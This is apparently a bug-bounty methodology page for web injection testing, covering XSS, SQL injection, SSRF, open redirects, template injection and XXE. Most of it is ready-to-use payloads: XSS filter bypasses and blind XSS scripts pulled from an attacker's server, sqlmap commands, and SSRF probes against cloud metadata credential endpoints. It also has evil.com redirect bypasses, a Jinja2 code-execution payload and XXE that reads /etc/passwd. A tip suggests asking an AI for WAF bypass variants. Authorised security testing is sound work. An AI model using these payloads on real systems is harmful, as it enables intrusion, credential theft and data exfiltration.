---
title: "Phase 6 - Input Validation & Injection Testing"
tags:
  - methodology
  - xss
  - sqli
  - ssrf
  - ssti
  - xxe
  - open-redirect
  - injection
phase: 6
created: 2026-05-27
status: active
---

# Phase 6 - Input Validation & Injection Testing

## Purpose

Injection vulnerabilities occur when user-controlled input is interpreted as code or commands. This phase covers XSS, SQLi, SSRF, SSTI, XXE, and open redirects - the core of web application exploitation.

> **ZSeano's principle:** When first starting on a program I tend to stick to what I know best. I look for filters in place and aim to bypass these. This creates a starting point and a lead to chase. Where there's a filter, there's usually a bypass.


## 6.1 Cross-Site Scripting (XSS)

XSS is the most common web vulnerability. Test every reflected parameter - not just for reflected XSS but for blind XSS too.

### Testing Process

**Step 1: Determine what's reflected and how**

```html
<!-- Test with non-malicious HTML first -->
<h2>test</h2>
<img src="x" />
<b>bold</b>

<!-- Is it reflected as raw HTML or HTML-encoded? -->
<!-- Raw: <h2>test</h2> → vulnerable -->
<!-- Encoded: &lt;h2&gt;test&lt;/h2&gt; → may still be bypassable -->
```

**Step 2: Test encoding handling**

```
%3Cscript%3E        → URL encoded
%253Cscript%253E    → Double URL encoded
%26lt;script%26gt;  → HTML entity encoded
\u003cscript\u003e  → Unicode escaped
```

**Step 3: Test filter bypasses**

```html
<!-- If <script> is filtered, try: -->
<ScRipt>alert(1)</ScRipt>           <!-- Case variation -->
<script >alert(1)</script >         <!-- Space in tag -->
<scr<script>ipt>alert(1)</script>   <!-- Nested tag -->
<svg onload=alert(1)>               <!-- SVG event -->
<img src=x onerror=alert(1)>        <!-- Image error -->
<body onload=alert(1)>              <!-- Body event -->
<iframe src="javascript:alert(1)">  <!-- JavaScript URI -->
<details open ontoggle=alert(1)>    <!-- HTML5 event -->
<input autofocus onfocus=alert(1)>  <!-- Focus event -->

<!-- If onerror= is filtered: -->
<img src=x onmouseover=alert(1)>
<svg><animate onbegin=alert(1)>

<!-- Incomplete tags (bypass strict parsers) -->
<script src=//evil.com?c=
<iframe src=//evil.com/c=

<!-- Encoding bypasses -->
<%00script>alert(1)</%00script>
<scr%09ipt>alert(1)</script>
<scr%0dipt>alert(1)</script>
```

**Step 4: Context-aware payloads**

```javascript
// Inside a JavaScript string:
// Input: var name = "USER_INPUT";
// Payload: "; alert(1); //
// Result: var name = ""; alert(1); //";

// Inside an HTML attribute:
// Input: <input value="USER_INPUT">
// Payload: " onmouseover="alert(1)
// Result: <input value="" onmouseover="alert(1)">

// Inside a URL:
// Input: <a href="USER_INPUT">
// Payload: javascript:alert(1)
```

### Blind XSS

Test every parameter for blind XSS - it may fire in an admin panel you can't see.

```html
<!-- Use XSS Hunter or your own server -->
"><script src=https://your-xss-hunter.com/payload.js></script>
'><script src=https://your-xss-hunter.com/payload.js></script>
javascript:eval('var a=document.createElement(\'script\');a.src=\'https://your-xss-hunter.com/payload.js\';document.body.appendChild(a)')

<!-- Test in: name fields, bio, address, support tickets, feedback forms -->
```

### XSS Checklist

```
[ ] Tested all reflected parameters
[ ] Tested stored input fields (bio, name, comments, messages)
[ ] Tested blind XSS in support/feedback forms
[ ] Tested file upload filenames for XSS
[ ] Tested HTTP headers (User-Agent, Referer) if reflected
[ ] Tested JSON responses reflected in HTML
[ ] Tested for DOM-based XSS (document.location, innerHTML, eval)
[ ] Tested mobile app separately
```

> **AI Tip:** Paste a WAF-blocked payload into an AI and ask: _"This payload is being blocked. The WAF appears to filter [X]. Suggest 10 bypass variations."_


## 6.2 SQL Injection

```bash
# Basic detection - look for errors or behavioral changes
'
''
`
')
"))
' OR '1'='1
' OR 1=1--
' OR 1=1#

# Time-based blind (most reliable, bypasses error suppression)
' OR SLEEP(5)--
' OR SLEEP(5)#
' UNION SELECT SLEEP(5),NULL--
'; WAITFOR DELAY '0:0:5'--   # MSSQL

# Use 15-30 second delays to confirm (avoid false positives from slow responses)

# Automated scanning with sqlmap
sqlmap -u "https://target.com/search?q=test" --dbs --batch
sqlmap -u "https://target.com/search?q=test" -p q --level=3 --risk=2

# POST request
sqlmap -u "https://target.com/login" --data="username=test&password=test" --dbs

# With Burp request file
sqlmap -r request.txt --dbs --batch
```

**SQLi checklist:**

```
[ ] Tested search fields
[ ] Tested login fields
[ ] Tested all URL parameters
[ ] Tested POST body parameters
[ ] Tested JSON parameters
[ ] Tested HTTP headers (User-Agent, X-Forwarded-For, Cookie)
[ ] Tested ORDER BY / sort parameters
[ ] Focused on legacy features (older code = more likely vulnerable)
```


## 6.3 Server-Side Request Forgery (SSRF)

SSRF tricks the server into making requests to internal resources.

### Where to Look

```
- Webhooks (URL input fields)
- URL preview / link unfurling features
- PDF/screenshot generators
- Import from URL features
- API integrations that fetch external content
- Parameters named: url, uri, link, src, source, dest, redirect, path, fetch
```

### Testing

```bash
# Basic SSRF test - use Burp Collaborator or interactsh
https://your-collaborator.burpcollaborator.net

# Internal network probing
http://localhost/
http://127.0.0.1/
http://0.0.0.0/
http://[::1]/
http://169.254.169.254/          # AWS metadata
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/ # GCP metadata
http://169.254.169.254/metadata/instance  # Azure metadata

# Bypass filters using redirects
# Host a redirect script: <?php header("Location: http://169.254.169.254/"); ?>
# Submit your server URL - if the target follows redirects, filter is bypassed

# Bypass IP filters
http://2130706433/          # 127.0.0.1 in decimal
http://0x7f000001/          # 127.0.0.1 in hex
http://127.1/               # Short form
http://127.0.0.1.nip.io/   # DNS rebinding helper

# Use open redirect as SSRF bypass
# If target filters external URLs but you have an open redirect:
https://target.com/redirect?url=http://169.254.169.254/
```

**SSRF checklist:**

```
[ ] Identified all URL-accepting parameters
[ ] Tested for internal network access
[ ] Tested AWS/GCP/Azure metadata endpoints
[ ] Tested redirect-based filter bypass
[ ] Tested open redirect chaining
[ ] Tested for blind SSRF (Burp Collaborator)
[ ] Tested third-party software (Jira, Jenkins, etc.) for SSRF features
```


## 6.4 Open URL Redirects

Open redirects are often "low severity" alone but become critical when chained with OAuth token leakage.

```bash
# Common redirect parameters
?return=https://evil.com
?returnUrl=https://evil.com
?redirect=https://evil.com
?goto=https://evil.com
?next=https://evil.com
?url=https://evil.com
?rUrl=https://evil.com
?cancelUrl=https://evil.com

# Filter bypass payloads
\/evil.com
\/\/evil.com
\\evil.com
//evil.com
//target.com@evil.com
/\/evil.com
https://evil.com%3F.target.com/
https://evil.com%2523.target.com/
https://target.com?c=.evil.com/
//%2F/evil.com
////evil.com
https://target.computer/
https://target.com.evil.com
/%0D/evil.com
/%09/evil.com
/%00/evil.com
//google%E3%80%82com

# If redirect is via window.location (not Location header), test XSS:
javascript:alert(1)
java%0d%0ascript%0d%0a:alert(1)
j%0d%0aava%0d%0aas%0d%0acrip%0d%0at%0d%0a:confirm`1`
java%07script:prompt`1`
```


## 6.5 Server-Side Template Injection (SSTI)

```bash
# Detection payloads - look for math evaluation in response
{{7*7}}          → 49 (Jinja2, Twig)
${7*7}           → 49 (FreeMarker, Thymeleaf)
<%= 7*7 %>       → 49 (ERB/Ruby)
#{7*7}           → 49 (Ruby)
*{7*7}           → 49 (Spring)
{{7*'7'}}        → 7777777 (Jinja2 specific)

# Jinja2 RCE
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()}}

# Use tplmap for automated detection
python3 tplmap.py -u "https://target.com/page?name=test"
```


## 6.6 XML External Entity (XXE)

```xml
<!-- Basic XXE - read local file -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>

<!-- Blind XXE via out-of-band -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://your-collaborator.com/xxe">]>
<root><data>&xxe;</data></root>

<!-- XXE via SVG file upload -->
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

**XXE checklist:**

```
[ ] Tested XML input fields
[ ] Tested file uploads that accept XML/SVG/DOCX/XLSX
[ ] Tested SOAP endpoints
[ ] Tested JSON endpoints with Content-Type changed to XML
[ ] Tested for blind XXE via out-of-band (Burp Collaborator)
```


## 6.7 Injection Testing Checklist

- [ ] XSS: reflected, stored, DOM-based, blind
- [ ] SQLi: error-based, time-based, all parameter types
- [ ] SSRF: URL parameters, webhooks, import features
- [ ] Open redirects: all redirect parameters, filter bypasses
- [ ] SSTI: template syntax in all input fields
- [ ] XXE: XML inputs, file uploads, SOAP
- [ ] Command injection: OS command parameters (`ping`, `nslookup`, `curl`)
- [ ] LDAP injection: login fields, search fields
- [ ] Header injection: User-Agent, Referer, X-Forwarded-For


## Decision Points

| Finding                  | Next Action                                                   |
| ------------------------ | ------------------------------------------------------------- |
| XSS found                | Check if CSRF protection is weak → chain for account takeover |
| Open redirect found      | Check OAuth flow → chain for token leakage                    |
| SSRF to internal network | Try AWS metadata endpoint for credentials                     |
| SQLi found               | Enumerate databases, check for file read/write                |
| SSTI found               | Attempt RCE via template engine-specific payload              |

→ Proceed to **[Phase 7 - File Upload Testing](./07-file-upload.md)**
